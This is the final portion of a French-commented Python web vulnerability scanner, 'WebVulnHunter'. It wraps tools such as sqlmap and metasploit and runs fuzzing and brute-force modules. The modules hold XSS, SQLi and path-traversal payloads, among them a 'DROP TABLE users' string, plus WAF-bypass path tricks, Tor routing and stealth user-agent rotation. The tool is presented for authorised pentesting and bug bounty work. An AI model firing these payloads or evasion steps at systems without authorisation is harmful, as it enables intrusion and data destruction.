    available = {t: _ext_which(t) for t in wanted if _ext_which(t)}

    if not available:
        log_info("  Aucun outil externe installé.")
        log_info("  sudo apt install nuclei nikto nmap whatweb dalfox wapiti3 sqlmap metasploit-framework")
        log_info("  gem install wpscan  |  bash <(curl testssl.sh/testssl.sh)")
        return

    log_info(f"  Outils disponibles ({len(available)}): {', '.join(available)}")
    log_info(f"  Sorties → {outdir}")

    runners = {
        "nuclei":     lambda: _run_nuclei(target, outdir, nuclei_templates, stealth),
        "nikto":      lambda: _run_nikto(target, outdir),
        "nmap":       lambda: _run_nmap(target, outdir),
        "whatweb":    lambda: _run_whatweb(target, outdir),
        "testssl":    lambda: _run_testssl(target, outdir),
        "dalfox":     lambda: _run_dalfox(target, outdir),
        "wpscan":     lambda: _run_wpscan(target, outdir, wpscan_token),
        "wapiti":     lambda: _run_wapiti(target, outdir),
        "sqlmap":     lambda: _run_sqlmap(target, outdir),
        "metasploit": lambda: _run_msf(target, outdir, state),
    }

    results = {}
    with ThreadPoolExecutor(max_workers=4, thread_name_prefix="exttools") as pool:
        fmap = {pool.submit(runners[t]): t for t in available}
        for fut in as_completed(fmap):
            t = fmap[fut]
            try:
                results[t] = fut.result()
            except Exception as e:
                results[t] = []
                log_info(f"  [{t}] erreur: {e}")

    total = 0
    for tool in wanted:
        if tool not in results:
            continue
        findings = results[tool]
        if not findings:
            log_sub(f"{tool} — aucun résultat")
            continue
        log_sub(f"{tool} — {len(findings)} finding(s)")
        for f in findings:
            state.add(f)
            log_vuln(f.severity, f.title, detail=f.detail[:120] if f.detail else "")
        total += len(findings)

    log_info(f"  Total outils externes: {total} finding(s) sur {len(available)} outils")


# ═══════════════════════════════════════════════════════════════════════════════
# MODULE TURBO : Fuzzing parallèle ultra-rapide (10-50x)
# ═══════════════════════════════════════════════════════════════════════════════
def mod_async_turbo(state, http, tor, rate=0):
    """Fuzzing agressif parallèle avec 500+ requêtes concurrentes."""
    try:
        import asyncio, aiohttp
    except ImportError:
        log_warn("asyncio/aiohttp non disponible — skipping AsyncTurbo")
        return

    async def fuzz_async_batch():
        timeout = aiohttp.ClientTimeout(total=10)
        connector = aiohttp.TCPConnector(limit=500, ssl=False)
        async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:

            payloads_quick = {
                "xss": ["<img src=x onerror='alert(1)'>", "'\"><script>alert(1)</script>"],
                "sqli": ["' OR '1'='1", "1' UNION SELECT NULL--"],
                "lfi": ["../../../etc/passwd", "....//....//....//etc/passwd"],
            }

            test_params = ["id", "q", "search", "data", "param"]
            tasks = []
            findings_found = []

            for param in test_params:
                for vuln_type, payloads in payloads_quick.items():
                    for payload in payloads:
                        url = f"{state.base_url}?{param}={urllib.parse.quote(payload)}"

                        async def test_url(test_url, pname, pload, vtype):
                            try:
                                async with session.get(test_url, ssl=False, allow_redirects=False) as r:
                                    text = await r.text()
                                    if vtype == "sqli" and any(s in text.lower() for s in ["sql", "syntax", "mysql", "ora-"]):
                                        return {"url": test_url, "type": vtype, "param": pname, "payload": pload}
                                    if vtype == "xss" and "<img" in text and "onerror" in text:
                                        return {"url": test_url, "type": vtype, "param": pname, "payload": pload}
                                    if vtype == "lfi" and any(s in text for s in ["root:", "bin/bash"]):
                                        return {"url": test_url, "type": vtype, "param": pname, "payload": pload}
                            except Exception:
                                pass
                            return None

                        tasks.append(test_url(url, param, payload, vuln_type))

            results = await asyncio.gather(*tasks, return_exceptions=False)
            findings_found = [r for r in results if r]

        return findings_found

    try:
        findings = asyncio.run(fuzz_async_batch())

        for finding_data in findings:
            f = Finding(
                severity="MOYEN",
                category="xss" if finding_data["type"] == "xss" else ("sqli" if finding_data["type"] == "sqli" else "lfi"),
                title=f"Vulnérabilité {finding_data['type'].upper()} — AsyncTurbo ({finding_data['param']})",
                detail=f"Payload: {finding_data['payload'][:50]}...",
                url=finding_data['url'],
                remediation="Valider et filtrer toutes les entrées utilisateur",
                cvss=CVSS_PRESETS.get("MOYEN_INFO", 5.0),
            )
            state.add(f)

        log_ok(f"AsyncTurbo terminé : {len(findings)} vulnérabilités détectées")
    except Exception as e:
        log_warn(f"AsyncTurbo erreur: {e}")


# ═══════════════════════════════════════════════════════════════════════════════
# MODULE BRUTEFORCE : Bruteforce + WAF Bypass intelligent
# ═══════════════════════════════════════════════════════════════════════════════
def mod_bruteforce_advanced(state, http, tor, wordlist_path=None):
    """Bruteforce directories + WAF bypass avec détection adaptatif."""

    default_dirs = [
        "admin", "login", "user", "api", "config", "backup", "test", "staging", "dev",
        "debug", "tmp", "upload", "media", "assets", "static", "js", "css",
        "wp-admin", "administrator", "phpmyadmin", ".git", ".env", "web.config",
    ]

    dirs_to_test = default_dirs
    if wordlist_path and os.path.exists(wordlist_path):
        try:
            with open(wordlist_path) as f:
                dirs_to_test = [line.strip() for line in f if line.strip()][:500]
        except:
            pass

    bypass_techniques = {
        "original": lambda u: u,
        "url_encode": lambda u: u.replace("/", "%2f"),
        "double_dot": lambda u: u.replace("/", "/..;/"),
        "tilde": lambda u: u + "~",
    }

    findings = []

    try:
        r = http.head(state.base_url, timeout=5)
        if any(sig in str(r.headers).lower() for sig in ["cloudflare", "mod_security", "waf"]):
            log_warn(f"[Brute] WAF détecté — activation des techniques de bypass")
    except:
        pass

    for directory in dirs_to_test[:100]:
        url = urllib.parse.urljoin(state.base_url, "/" + directory)

        for technique_name, technique_func in bypass_techniques.items():
            test_url = technique_func(url)

            try:
                r = http.head(test_url, timeout=3, allow_redirects=False)

                if r.status_code in [200, 301, 302, 401, 403]:
                    findings.append({
                        "path": directory,
                        "status": r.status_code,
                        "url": test_url,
                        "bypass": technique_name,
                    })
                    log_ok(f"[Brute] Trouvé: {directory} ({r.status_code}) via {technique_name}")
                    break
            except:
                pass

    for finding_data in findings:
        f = Finding(
            severity="MOYEN" if finding_data["status"] in [200, 301] else "INFO",
            category="dirlist",
            title=f"Directory exposé: /{finding_data['path']} ({finding_data['status']})",
            detail=f"Bypass technique: {finding_data['bypass']}",
            url=finding_data['url'],
            remediation="Restreindre l'accès aux directories sensibles",
        )
        state.add(f)

    if findings:
        log_ok(f"Bruteforce terminé : {len(findings)} directories trouvés")


# ═══════════════════════════════════════════════════════════════════════════════
# MODULE FUZZ JS : Fuzzing JavaScript + Crawl dynamique
# ═══════════════════════════════════════════════════════════════════════════════
def mod_fuzz_js(state, http, tor):
    """Fuzzing agressif sur tous les paramètres découverts dynamiquement."""

    aggressive_payloads = {
        "xss": [
            "<img src=x onerror='alert(1)'>",
            "<svg onload='alert(1)'>",
            "'\"><script>alert(1)</script>",
            "<input onfocus='alert(1)' autofocus>",
            "';alert(1);//",
        ],
        "sqli": [
            "' OR '1'='1",
            "1' UNION SELECT NULL--",
            "'; DROP TABLE users--",
            "1' AND 1=1--",
        ],
        "lfi": [
            "../../../etc/passwd",
            "....//....//etc/passwd",
            "..\\..\\..\\windows\\win.ini",
        ],
    }

    common_params = ["id", "q", "search", "user", "email", "name", "data", "filter", "sort"]
    findings = []

    for endpoint in state.endpoints[:50]:
        base_endpoint = endpoint.split("?")[0]

        for param in common_params:
            for vuln_type, payloads in aggressive_payloads.items():
                for payload in payloads[:3]:
                    test_url = f"{base_endpoint}?{param}={urllib.parse.quote(payload)}"

                    try:
                        r = http.get(test_url, timeout=3)

                        if vuln_type == "xss" and payload in r.text and ("<img" in r.text or "onerror" in r.text):
                            findings.append({"url": test_url, "type": "XSS", "param": param})
                            log_ok(f"[FuzzJS] XSS trouvé: {param}")

                        elif vuln_type == "sqli" and any(sig in r.text.lower() for sig in ["sql", "syntax error", "mysql"]):
                            findings.append({"url": test_url, "type": "SQLi", "param": param})
                            log_ok(f"[FuzzJS] SQLi trouvé: {param}")

                        elif vuln_type == "lfi" and any(sig in r.text for sig in ["root:", "bin/bash", "permission denied"]):
                            findings.append({"url": test_url, "type": "LFI", "param": param})
                            log_ok(f"[FuzzJS] LFI trouvé: {param}")

                    except:
                        pass

    for finding_data in findings:
        f = Finding(
            severity="HAUT" if finding_data["type"] in ["SQLi", "LFI"] else "MOYEN",
            category=finding_data["type"].lower(),
            title=f"Vulnérabilité {finding_data['type']} — FuzzJS ({finding_data['param']})",
            detail=f"Paramètre vulnérable: {finding_data['param']}",
            url=finding_data['url'],
            remediation="Valider et encoder toutes les entrées utilisateur",
        )
        state.add(f)

    if findings:
        log_ok(f"FuzzJS terminé : {len(findings)} vulnérabilités détectées")


# ══════════════════════════════════════════════════════════════════
# MAIN - PARALLÉLISATION
# ══════════════════════════════════════════════════════════════════
def scan_domain_subprocess(args_dict):
    """Lance un scan via subprocess pour un domaine unique."""
    import subprocess
    cmd = ["python3", __file__, "-t", args_dict['target']]
    cmd.extend(["-o", args_dict['output_dir']])
    if args_dict.get('threads'): cmd.extend(["-T", str(args_dict['threads'])])
    if args_dict.get('wordlist'): cmd.extend(["-w", args_dict['wordlist']])
    if args_dict.get('extensions'): cmd.extend(["-x", args_dict['extensions']])
    if args_dict.get('rate'): cmd.extend(["-r", str(args_dict['rate'])])
    if args_dict.get('no_tor'): cmd.append("--no-tor")
    if args_dict.get('no_fuzz'): cmd.append("--no-fuzz")
    if args_dict.get('deep'): cmd.append("--deep")
    if args_dict.get('fast'): cmd.append("--fast")
    if args_dict.get('ai_report'): cmd.append("--ai-report")
    if args_dict.get('browser'): cmd.append("--browser")
    if args_dict.get('stealth'): cmd.append("--stealth")
    if args_dict.get('turbo'): cmd.append("--turbo")
    if args_dict.get('brute'): cmd.append("--brute")
    return subprocess.run(cmd, capture_output=False)

def process_domain_list(args):
    """Traite une liste de domaines en parallèle."""
    from multiprocessing import Pool

    if not os.path.isfile(args.list):
        _console_print(f"{X.R}[!] Fichier '{args.list}' non trouvé")
        return

    with open(args.list, 'r') as f:
        targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]

    if not targets:
        _console_print(f"{X.R}[!] Aucun domaine valide dans {args.list}")
        return

    _console_print(f"\n{X.BD}{X.CY}[*] Traitement de {len(targets)} domaines avec {args.parallel} workers parallèles{X.W}\n")

    args_dict_list = []
    for target in targets:
        args_dict = {
            'target': target,
            'output_dir': args.output,
            'threads': args.threads,
            'wordlist': args.wordlist,
            'extensions': args.extensions,
            'rate': args.rate,
            'no_tor': args.no_tor,
            'no_fuzz': args.no_fuzz,
            'deep': args.deep,
            'fast': args.fast,
            'ai_report': args.ai_report,
            'browser': args.browser,
            'stealth': args.stealth,
            'turbo': args.turbo,
            'brute': args.brute,
        }
        args_dict_list.append(args_dict)

    with Pool(args.parallel) as pool:
        results = pool.map(scan_domain_subprocess, args_dict_list)

    _console_print(f"\n{X.G}{X.BD}[✓] Tous les scans sont terminés{X.W}")
    return results

# ══════════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════════
def main():
    parser = argparse.ArgumentParser(description="WebVulnHunter v9.0 — AI-Powered Scanner")
    parser.add_argument("-t","--target",required=False)
    parser.add_argument("-l","--list",default=None,help="Fichier avec liste de domaines (un par ligne)")
    parser.add_argument("--parallel",type=int,default=3,help="Nombre de scans parallèles (défaut: 3)")
    parser.add_argument("-o","--output",default="./results")
    parser.add_argument("-T","--threads",type=int,default=30)
    parser.add_argument("-w","--wordlist")
    parser.add_argument("-x","--extensions")
    parser.add_argument("-r","--rate",type=int,default=0)
    parser.add_argument("--no-tor",action="store_true",
        help="Désactive l'adaptation des timeouts/concurrence à la latence Tor. Le routage Tor "
             "lui-même, si souhaité, se fait en lançant ce script sous proxychains (ou via le "
             "step penforge, qui le fait déjà pour chaque étape).")
    parser.add_argument("--no-fuzz",action="store_true")
    parser.add_argument("--deep",action="store_true")
    parser.add_argument("--fast",action="store_true",
        help="Mode rapide: 50 threads, skip tests lents (timing SQLi)")
    parser.add_argument("--ai-report",action="store_true")
    parser.add_argument("--nvd",action="store_true",help="CVE lookup live via NVD API")
    parser.add_argument("--modules",
        help="recon,crawl,headers,sensitive,vulns,wayback,advanced,fuzz,cve,chain,bypass403,idor,jwt,cache,leaks,breach,tools")
    parser.add_argument("--hibp-key", default=None,
        help="Clé API Have I Been Pwned (https://haveibeenpwned.com/API/Key)")
    parser.add_argument("--github-token", default=None,
        help="Token GitHub pour augmenter le rate limit de la recherche de code")
    parser.add_argument("--dehashed-email", default=None,
        help="Email Dehashed pour l'API de breach (--dehashed-key requis)")
    parser.add_argument("--dehashed-key", default=None,
        help="Clé API Dehashed")
    parser.add_argument("--google-key", default=None,
        help="Clé API Google Custom Search (100 req/jour gratuit)")
    parser.add_argument("--google-cx", default=None,
        help="ID du moteur Google Custom Search (cx=...)")
    parser.add_argument("--bing-key", default=None,
        help="Clé API Bing Web Search (Azure, 1000 req/mois gratuit)")
    parser.add_argument("--intelx-key", default=None,
        help="Clé API IntelligenceX phonebook (gratuit sur intelx.io)")
    parser.add_argument("--hunter-key", default=None,
        help="Clé API Hunter.io — email discovery (25 req/mois gratuit)")
    parser.add_argument("--shodan-key", default=None,
        help="Clé API Shodan — services exposés (compte gratuit)")
    parser.add_argument("--rapidapi-key", default=None,
        help="Clé RapidAPI — BreachDirectory (50 req/mois gratuit)")
    parser.add_argument("--ext-tools", default=None,
        help="Outils externes à lancer: all ou liste comma-séparée (nuclei,nikto,nmap,whatweb,testssl,dalfox,wpscan,wapiti,sqlmap,metasploit)")
    parser.add_argument("--nuclei-templates", default=None,
        help="Templates nuclei à utiliser (ex: cves,exposures,misconfiguration)")
    parser.add_argument("--wpscan-token", default=None,
        help="Token API WPScan (https://wpscan.com/api/token) pour les vulnérabilités WordPress")
    parser.add_argument("--stealth", action="store_true",
        help="Mode furtif: throttle auto, rotation UA, pas de fuzzing agressif")
    # v8.0: TURBO Extensions
    parser.add_argument("--turbo", action="store_true",
        help="Activer AsyncTurbo (500+ requêtes parallèles) — 10-50x plus rapide")
    parser.add_argument("--brute", action="store_true",
        help="Activer BruteAdvanced (bruteforce + WAF bypass) sur directories")
    parser.add_argument("--fuzz-js", action="store_true",
        help="Activer FuzzJS (fuzzing agressif sur tous les params)")
    # v8.0: Auth
    parser.add_argument("--auth-url", help="URL/path de login (ex: /login, /admin/auth)")
    parser.add_argument("--auth-user", help="Nom d'utilisateur pour login")
    parser.add_argument("--auth-pass", help="Mot de passe pour login")
    parser.add_argument("--auth-cookie", help="Cookie d'auth direct (ex: 'PHPSESSID=abc123')")
    # v8.0: Playwright browser
    parser.add_argument("--browser", action="store_true",
        help="Active le module Playwright (crawl JS-rendered, DOM-XSS, screenshots)")
    parser.add_argument("--browser-head", action="store_true",
        help="Lance le navigateur en mode visible (non headless) — debug")
    # v8.0: API mode
    parser.add_argument("--api-mode", action="store_true",
        help="Sortie JSON uniquement (pas de couleurs, pas de progress, stdout=JSON)")
    parser.add_argument("-v","--verbose", action="store_true",
        help="Mode verbeux — affiche chaque requête, payload et test en temps réel")
    args = parser.parse_args()

    # Validation: target ou list requis
    if not args.target and not args.list:
        parser.error("Vous devez fournir soit -t/--target soit -l/--list")

    # Mode liste: traiter plusieurs domaines en parallèle
    if args.list:
        process_domain_list(args)
        return

    # API mode: suppress all interactive output
    if args.api_mode:
        set_api_mode(True)
    if args.verbose:
        set_verbose(True)
        log_info("Mode verbeux activé — détails temps-réel des tests")

    if not args.api_mode:
        print(f"""
{X.M}{X.BD}╦ ╦╔═╗╔╗ ╦  ╦╦ ╦╔╗╔╔╦╗╔═╗╦═╗  ╔═╗╦
║║║║╣ ╠╩╗╚╗╔╝╠═╣║║║ ║ ║╣ ╠╦╝  ╠═╣║
╚╩╝╚═╝╚═╝ ╚╝ ╩ ╩╝╚╝ ╩ ╚═╝╩╚═  ╩ ╩╩{X.W}
{X.CY}  v8.0 — LFI|CMDi|Smuggling|GraphQL|WS|SQLi|Proto + Auth + CVSS 3.1{X.W}
{X.DIM}  Modules: recon|crawl|headers|sensitive|vulns|wayback|advanced|fuzz|cve|chain|breach|tools{X.W}
{X.R}  ⚠  Pentest autorisé / Bug Bounty uniquement{X.W}
""")

    # Fast mode
    if args.fast:
        args.threads = max(args.threads, 50)
        log_info(f"Mode FAST activé — {args.threads} threads, skip blind SQLi timing")

    # Perf info
    if HAS_REQUESTS:
        log_ok("Connection pooling activé (requests.Session)")
    else:
        log_warn("pip install requests pour activer le connection pooling")
    if args.browser and not HAS_PLAYWRIGHT:
        log_warn("--browser demandé mais Playwright absent — pip install playwright && playwright install chromium")
    target = args.target.rstrip("/")
    if not target.startswith("http"): target = f"https://{target}"
    domain = re.sub(r"^https?://","",target).split("/")[0]
    state = ScanState(target=target,domain=domain,base_url=target,output_dir=args.output)
    os.makedirs(state.output_dir, exist_ok=True)
    global _log_file
    _log_file = open(os.path.join(state.output_dir,"scan.log"),"a")
    log_ok(f"Cible: {X.BD}{target}{X.W}")

    tor = TorManager(enabled=not args.no_tor)
    tor.start()
    http = SmartHTTP(tor)
    if args.rate:
        http.set_rate(args.rate)

    # Vérification de connectivité (informatif) : confirme que le trafic sort bien via Tor quand
    # --no-tor n'est pas passé. Le routage lui-même n'est plus géré par ce script — cf. TorManager.
    if tor.enabled:
        log_info("Test de connectivité Tor...")
        test_r = http.get("https://check.torproject.org/api/ip", timeout=20, retries=1)
        if test_r and test_r.get("status") == 200:
            try:
                data = json.loads(test_r["body"])
                if data.get("IsTor"):
                    log_ok(f"Tor vérifié — IP de sortie: {X.G}{data.get('IP','?')}{X.W}")
                else:
                    log_warn(f"Requête OK mais PAS via Tor (IP: {data.get('IP','?')}) — "
                             f"lancer ce script sous proxychains pour router via Tor")
            except Exception: log_ok("Connexion vérifiée (réponse reçue)")
        else:
            log_warn("Test de connectivité échoué — les résultats peuvent être incomplets")

    # Authentification
    if args.auth_cookie:
        http.authenticate(target, "", "", "", cookie=args.auth_cookie)
    elif args.auth_url and args.auth_user and args.auth_pass:
        if not http.authenticate(target, args.auth_url, args.auth_user, args.auth_pass):
            log_warn("Authentification échouée — scan en mode non-authentifié")

    # Mode stealth: throttle auto + rotation UA
    if args.stealth:
        log_warn("Mode STEALTH activé — throttle + rotation User-Agent")
        http._adaptive_delay = 1.5
        http._stealth_uas = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/121.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64; rv:122.0) Gecko/20100101 Firefox/122.0",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Edg/121.0.0.0",
            "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148 Safari/604.1",
        ]
        import random
        _orig_get = http.get
        def _stealth_get(*a, **kw):
            http.ua = random.choice(http._stealth_uas)
            return _orig_get(*a, **kw)
        http.get = _stealth_get

    mods = [m.strip() for m in args.modules.split(",")] if args.modules else \
        (["recon","crawl","headers","sensitive","vulns","wayback","advanced"] +
         ([] if args.no_fuzz else ["fuzz"]) +
         ["cve","chain","idor","jwt","cache","leaks","bypass403","breach","tools"] +
         (["turbo"] if args.turbo else []) +
         (["brute"] if args.brute else []) +
         (["fuzz-js"] if args.fuzz_js else []))

    signal.signal(signal.SIGINT, lambda s,f: (mod_chain(state,http,tor),
        generate_report(state, http), sys.exit(0)))

    # Plan d'exécution ordonné — permet le suivi de progression
    _fuzz_exts = None
    if "fuzz" in mods and args.extensions:
        _fuzz_exts = [""]+[x if x.startswith(".") else f".{x}"
                          for x in args.extensions.split(",")]

    plan = []
    if "recon"     in mods: plan.append(("recon",     lambda: mod_recon(state,http,tor)))
    if "crawl"     in mods: plan.append(("crawl",     lambda: mod_crawl(state,http,tor, 200 if args.deep else 80, 5 if args.deep else 3)))
    if args.browser and HAS_PLAYWRIGHT:
                             plan.append(("browser",   lambda: mod_browser(state, http, args)))
    if "headers"   in mods: plan.append(("headers",   lambda: mod_headers(state,http,tor)))
    if "sensitive" in mods: plan.append(("sensitive", lambda: mod_sensitive(state,http,tor)))
    if "vulns"     in mods: plan.append(("vulns",     lambda: mod_vulns(state,http,tor)))
    if "wayback"   in mods: plan.append(("wayback",   lambda: mod_wayback(state,http,tor)))
    if "advanced"  in mods: plan.append(("advanced",  lambda: mod_advanced_vulns(state,http,tor, fast=args.fast)))
    if "fuzz"      in mods: plan.append(("fuzz",      lambda e=_fuzz_exts: mod_fuzz(state,http,tor,args.wordlist,e,args.threads,args.rate)))
    if "cve"       in mods: plan.append(("cve",       lambda: mod_cve(state,http,tor, nvd_live=args.nvd)))
    if "chain"     in mods: plan.append(("chain",     lambda: mod_chain(state,http,tor)))
    if "idor"      in mods: plan.append(("idor",      lambda: mod_idor(state,http,tor)))
    if "jwt"       in mods: plan.append(("jwt",       lambda: mod_jwt(state,http,tor)))
    if "cache"     in mods: plan.append(("cache",     lambda: mod_cache_poison(state,http,tor)))
    if "leaks"     in mods: plan.append(("leaks",     lambda: mod_leaks(state,http,tor)))
    if "bypass403" in mods: plan.append(("bypass403", lambda: (mod_bypass403(state,http,tor), mod_bypass403_cookies(state,http))))
    if "breach"    in mods: plan.append(("breach",    lambda: mod_breach(state,http,tor,
                                hibp_key=args.hibp_key, github_token=args.github_token,
                                dehashed_email=args.dehashed_email, dehashed_key=args.dehashed_key,
                                google_key=args.google_key, google_cx=args.google_cx,
                                bing_key=args.bing_key, intelx_key=args.intelx_key,
                                hunter_key=args.hunter_key, shodan_key=args.shodan_key,
                                rapidapi_key=args.rapidapi_key)))
    if "tools"     in mods: plan.append(("tools",     lambda: mod_external_tools(state,http,tor,
                                selected=args.ext_tools, nuclei_templates=args.nuclei_templates,
                                wpscan_token=args.wpscan_token, stealth=args.stealth)))
    if "turbo"     in mods: plan.append(("turbo",     lambda: mod_async_turbo(state,http,tor,rate=args.rate)))
    if "brute"     in mods: plan.append(("brute",     lambda: mod_bruteforce_advanced(state,http,tor,wordlist_path=args.wordlist)))
    if "fuzz-js"   in mods: plan.append(("fuzz-js",   lambda: mod_fuzz_js(state,http,tor)))

    _total      = len(plan)
    _t0         = time.time()
    _SKIP       = threading.Event()
    _kb_active  = [True]

    def _start_kb_listener():
        """Thread daemon : écoute 's' pour skipper le module courant."""
        def _listen():
            try:
                import termios, tty, select as _sel
                fd  = sys.stdin.fileno()
                old = termios.tcgetattr(fd)
                tty.setcbreak(fd)
                try:
                    while _kb_active[0]:
                        if _sel.select([sys.stdin], [], [], 0.2)[0]:
                            ch = sys.stdin.read(1)
                            if ch.lower() == 's':
                                _SKIP.set()
                                _console_print(f"\n  {X.Y}[!]{X.W} 's' — "
                                      f"interruption du module en cours...", flush=True)
                finally:
                    termios.tcsetattr(fd, termios.TCSADRAIN, old)
            except Exception:
                pass
        t = threading.Thread(target=_listen, daemon=True, name="kb_listener")
        t.start()
        return t

    def _show_progress(step, name):
        if args.api_mode:
            return
        pct  = int((step - 1) / _total * 100)
        done = int((step - 1) / _total * 20)
        bar  = f"{X.G}{'▓' * done}{X.DIM}{'░' * (20 - done)}{X.W}"
        ela  = time.time() - _t0
        if step > 1 and ela > 0:
            eta_s  = ela / (step - 1) * (_total - step + 1)
            suffix = f"  {X.DIM}~{int(eta_s//60)}m{int(eta_s%60):02d}s restant{X.W}"
        else:
            suffix = ""
        print(f"\n{X.BD}{X.CY}  [{step}/{_total} — {pct:3d}%] {bar}  {name}{suffix}")

    if not args.api_mode:
        print(f"  {X.DIM}Astuce : appuyer sur 's' pour passer au module suivant{X.W}")
    _kb_thread = _start_kb_listener()

    try:
        for _step, (_name, _fn) in enumerate(plan, 1):
            _show_progress(_step, _name)
            _SKIP.clear()
            _mod_t = threading.Thread(target=_fn, daemon=True, name=f"mod_{_name}")
            _mod_t.start()
            while _mod_t.is_alive():
                _mod_t.join(timeout=0.5)
                if _SKIP.is_set():
                    if not args.api_mode:
                        print(f"  {X.Y}[!]{X.W} Module '{_name}' interrompu "
                              f"{X.DIM}(résultats partiels conservés){X.W}", flush=True)
                    break

        ela = time.time() - _t0
        if not args.api_mode:
            bar = f"{X.G}{'▓' * 20}{X.W}"
            print(f"\n{X.G}{X.BD}  [{_total}/{_total} — 100%] {bar}  terminé"
                  f"  {X.DIM}({int(ela//60)}m{int(ela%60):02d}s){X.W}")
        generate_report(state, http)
        if args.ai_report: ai_report(state)
    finally:
        _kb_active[0] = False
        if _log_file: _log_file.close()

    # API mode: output structured JSON to stdout
    if args.api_mode:
        api_output = {
            "tool": "WebVulnHunter v9.0",
            "target": state.base_url,
            "domain": state.domain,
            "risk_score": state.risk_score(),
            "stats": state.stats(),
            "authenticated": http._authenticated,
            "findings": [{
                "severity": f.severity,
                "category": f.category,
                "title": f.title,
                "detail": f.detail,
                "url": f.url,
                "evidence": f.evidence,
                "cvss": round(_cvss_for_finding(f), 1),
                "remediation": f.remediation,
            } for f in state.findings],
            "technologies": [{"name":t.name,"version":t.version,"confidence":t.confidence}
                             for t in state.technologies],
            "open_ports": state.open_ports,
            "subdomains": state.subdomains[:50],
        }
        print(json.dumps(api_output, indent=2, ensure_ascii=False))
    else:
        print(f"\n{X.G}{X.BD}[✓] Scan terminé ! → {state.output_dir}/{X.W}")
        # Performance stats
        cache_hits = getattr(http, '_cache_hits', 0)
        total_reqs = len(http._request_times) if http._request_times else 0
        avg_t = f"{http.avg_time*1000:.0f}ms" if total_reqs else "N/A"
        print(f"  {X.DIM}Perf: {total_reqs} requêtes | avg {avg_t} | "
              f"cache hits: {cache_hits} | "
              f"pooling: {'oui' if HAS_REQUESTS else 'non'} | "
              f"auth: {'oui' if http._authenticated else 'non'}{X.W}\n")

if __name__ == "__main__":
    main()
